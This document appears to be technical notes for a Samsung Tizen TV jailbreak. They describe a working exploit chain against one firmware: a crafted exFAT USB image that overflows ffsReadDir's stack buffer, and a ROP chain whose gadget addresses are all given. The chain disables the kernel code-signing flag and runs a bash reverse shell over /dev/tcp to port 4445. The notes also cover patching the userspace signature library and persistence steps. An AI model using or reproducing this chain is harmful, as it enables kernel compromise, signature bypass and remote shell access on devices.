# Technical notes — tested target chain

These notes describe the exact chain for the tested target. Every kernel
address is specific to the `T-KTSNAKUC-1350.7` kernel (`Linux 4.1.10`, build
`Tue Jun 18 20:41:02 UTC 2024`). If your kernel differs, use
[ADAPTING.md](ADAPTING.md).

## Target identity

- Model: Samsung UN40N5200AFXZA, platform `18_KANTS_FHD`
- Firmware: `T-KTSNAKUC-1350.7` (`T-KTSNAKUC-REL-202408012318`)
- Kernel base: `0xc0008000`; ARMv7, PREEMPT, 4 CPUs
- Boot cmdline: `root=/dev/mmcblk0p19 rootfstype=vdfs ro ... quiet`
- Partitions: `/` = p19 (VDFS, read-only); `/opt` = p21 (VDFS, rw, ~816 MB);
  `/mnt/systemrw` = p20 (VDFS, rw, 50 MB); USB stick as `/dev/sda`
  (p1 exFAT at LBA 2048, 8 MiB; p2 FAT32 at LBA 18432, 64 MiB)
- Rootfs is read-only, but `mount --bind` works over files; `/opt` is writable.
- `/proc/kallsyms` is absent; `/dev/mem`, `/dev/kmem` are absent; kernel text is
  read-only (Novatek MAU/ntkMP regions). The working cave is in `PreInit.ko`
  module memory instead.

## 1. Trigger: exFAT `ffsReadDir` stack overflow

The shipped exFAT modules are `exfat_core.ko` and `exfat_fs.ko`. When the TV's
media scanner enumerates the root directory of p1, `exfat_iterate` →
`FsReadDir` → `ffsReadDir` reads crafted `0xC1` NAME entries.

- `ffsReadDir` (exfat_core.ko, offset `0x258c`) copies 30-byte fragments for
  `num_ext` entries into a fixed stack buffer `uniname`. A crafted STREAM entry
  with `name_len=255` and matching `name_hash` drives the happy path; a crafted
  file set with too many `0xC1` NAME entries overflows `uniname` into the saved
  register block.
- Saved register block relative to `uniname` (from the frame layout):
  `r4=+520, r5=+524, r6=+528, r7=+532, r8=+536, r9=+540, sl=+544, fp=+548,
  sp=+552, pc=+556`.
- The trigger puts an `ldm` pivot in `pc`, with `r4=0xbe879aa0`,
  `fp=0xbe879af0`, `sp=0xbe879f80`. On the happy path, `ip` equals
  `uniname + 1428`; `mk_trigger.py --inject-allow-zero 1428:<cave>` places the
  ROP blob there.
- `num_ext=66` entries=65, stream length 1950, cave blob 520 bytes for the
  current stage. The builder computes `num_ext` automatically:
  `ceil((1428 + len(cave)) / 30) + 1`.
- exFAT constraint: **no zero 16-bit halfword** may appear in the payload
  stream (the name copy stops at zero). The injected stream/blob has only one
  allowed zero halfword at blob offset `0xa` (`copy_len` high halfword); the
  builders check this.
- The ASCII pattern `A-Z` cycling supplies the expected name hash/upcase
  behavior.

## 2. Module-slack cave and ROP chain

`PreInit.ko` loads at a deterministic address on this firmware:

```
PreInit  436664 bytes  Live 0xbe80f000  -> ends 0xbe879a78
allocation page-rounded to 0xbe87a000  -> mapped slack 0xbe879a78..0xbe879fff
```

This slack is writable and executable (no strict module RO/NX on this kernel).
The chain copies a stage there:

```
DEST        0xbe879aa0  memcpy destination
CAVE        0xbe879ac8  copy-window exit frame
STORE_FRAME 0xbe879af0  save-r1 epilogue frame
STAGE0      0xbe879b0c  28-byte coherent-flush stub
FLUSH_FRAME 0xbe879b24  flush-gadget epilogue frame
FULL        0xbe879b38  full stage (max 0x288 = 648 bytes before SAVE_IP)
SAVE_IP     0xbe879dc0  saved source pointer (stage stack)
SCRATCH     0xbe879e00  stage stack/argv/scratch
FAKE_SP     0xbe879f80  scratch stack for memcpy/flush
```

Gadgets/symbols used (kernel base `0xc0008000`):

| Name | Address | Notes |
|---|---|---|
| `ldm_ip` pivot | `0xc049e2bc` | `ldm ip,{r2,r3,r4,r7,r8,r9,sl,sp,lr,pc}` |
| `copy_window` | `0xc00fbc9c` | `mov r2,r4; mov r1,ip; mov r0,r6; blx r3` |
| `memcpy` | `0xc01eb8e0` | preserves fp; advances r1 |
| `save_r1` | `0xc015654c` | `str r1,[r6]; sub sp,fp,#0x1c; ldm ...` |
| small flush gadget | `0xc0012690` | `add r1,r4,#28; mov r0,r4; bl coherent; ...` |
| `v7_coherent_kern_range` | `0xc001c368` | exported symbol |
| `call_usermodehelper` | `0xc0035b34` | exported symbol |
| `schedule_timeout_uninterruptible` | `0xc048c350` | exported symbol |
| `printk` | `0xc048755c` | exported symbol |
| `SfdUepVerifyFileSignature` | `0xc01c1514` | exported symbol, found via `__ksymtab` |
| `s_uepStatus` (UEP enable flag) | `0xc05c5cdc` | `.data` int, initial value 1; write 0 to disable UEP |

Earlier text-cave chains (writing into `0xc0008xxx` kernel `.text`) faulted
because `.text` is read-only; using a fake stack inside read-only text caused
recursive aborts and silent hangs with no oops. The module slack avoids both.

## 3. Stage

`tools/build_stage_boot.py` produces a 368-byte stage (fits under the 648-byte
limit):

1. Reloads saved `r1` from `SAVE_IP`, builds a stack below it (`sp = r1 - 0x400
   - 0x80`, 8-byte aligned).
2. Writes `0` to the kernel UEP enable flag `s_uepStatus` at `0xc05c5cdc`
   (writable `.data`, initial value `1`), then calls
   `v7_coherent_kern_range(0xc05c5cdc, 0xc05c5ce0)`. The UEP verifier reads
   this flag on every check and immediately returns the
   "signature correct" status when it is 0.

   Note: patching the verifier function itself at `0xc01c1514` (in read-only
   kernel `.text`/MAU-protected code) did **not** take effect on this target;
   the `.data` status-flag write is the working method.
3. Builds `argv = { "/bin/bash", "-c", cmd }` at `0xbe879e40` and calls
   `call_usermodehelper("/bin/bash", argv, NULL, 0)`.
4. The command (default):
   ```
   bash -c '. /opt/dsh/root_boot.sh' >/dev/kmsg 2>&1; \
   exec 9<>/dev/tcp/<PC>/4445 || exit 1; \
   printf 'KANT-SHELL uid=%s\n' "$UID" >&9; \
   exec /bin/sh -i <&9 >&9 2>&9
   ```
   The optional `/opt/dsh/root_boot.sh` is sourced via `bash -c`, so it works
   even before the UEP lib patch (only inline commands are used).
5. Parks the corrupted exFAT worker thread forever in
   `schedule_timeout_uninterruptible(0x7fffffff)`.

The stage must be ≤ `0x288` bytes before `SAVE_IP`; the builder enforces this.

## 4. UEP patch

Two independent layers exist on this TV:

- **Kernel UEP (ELF/`.so` exec and mmap):** disabled by setting the writable
  `.data` flag `s_uepStatus` at `0xc05c5cdc` from `1` to `0` in the stage.
  This is RAM-only and is reapplied by the stage on each cold boot.
  (The exported verifier `SfdUepVerifyFileSignature` is at `0xc01c1514`;
  patching that read-only text location was ineffective in testing.)
- **User-space script UEP (`libkUEPUser.so`):** patched bash calls
  `verifyFile` from this library when executing a script file. `tools/patch_uep_lib.py`
  patches `verifyFileWihtoutKey` (`0x4220`) and `verifyFile` (`0x45f0`) to
  return 1 using Thumb-2 bytes `01 20 70 47` (`movs r0,#1; bx lr`; bash's
  `uep_verify` treats nonzero as allowed). The library is Thumb-2 even
  though some disassemblers default to ARM; patching it with ARM byte
  sequences causes SIGILL. The library is proprietary and not shipped;
  patch your own copy from the TV. `root_boot.sh` bind-mounts
  `/opt/dsh/overlay/libkUEPUser_patch.so` over `/lib/libkUEPUser.so` and
  `/usr/lib/libkUEPUser.so`.

Before deploying the UEP lib patch, do not invoke unsigned script files as
`bash /path/script.sh`: on a boot where the USB exFAT mount is deadlocked, the
UEP checker walks `/opt/media` and hangs in D-state. Use `bash -c '...'` or
source from `bash -c` until the overlay is in place.

## 5. Deadlocked exFAT mount and other operational caveats

- The parked worker holds the exFAT mutex forever; any later `statfs`/`readdir`
  on `/opt/media/USBDriveA1` blocks forever. This is why root-shell commands
  must avoid `/opt/media` and argument-less `df`/`mount`.
- SMACK labels: system services running as `owner` may have
  `System::Privileged`; the owner systemd `--user` manager is `System`; user
  units run as `User`. A `User` process can signal service PIDs read from
  `/sys/fs/cgroup/systemd/system.slice/<unit>/cgroup.cgroup.procs` but cannot
  read their `/proc/<pid>/status` or stop them via systemctl. The example
  owner hook uses cgroup.procs + `kill -9`.
- `systemctl --force reboot` works as root; plain `systemctl reboot` fails
  because Tizen's unit set lacks `systemd-reboot.service`.
- `/mnt/systemrw` and `/opt` are writable VDFS; `/` is read-only. Bind mounts
  over rootfs files work, but reside in RAM and vanish on reboot unless
  recreated by `root_boot.sh`.

## 6. Integration status

Validated on the tested UN40N5200 after deployment: the compact stage
disables kernel UEP (unsigned ARM ELF executes directly), `root_boot.sh`
mounts the `/etc/hosts` and patched `libkUEPUser.so` overlays, masks/stops the
SWU/background-update units, starts key-only Dropbear SSH on port 2222, and
the owner hook auto-launches `FreeMyTVio.FreeMyTV`. The pre-UEP shell stage
was the earlier hardware validation. Re-validate on your own unit; see
[ADAPTING.md](ADAPTING.md) for diagnostics and test steps.
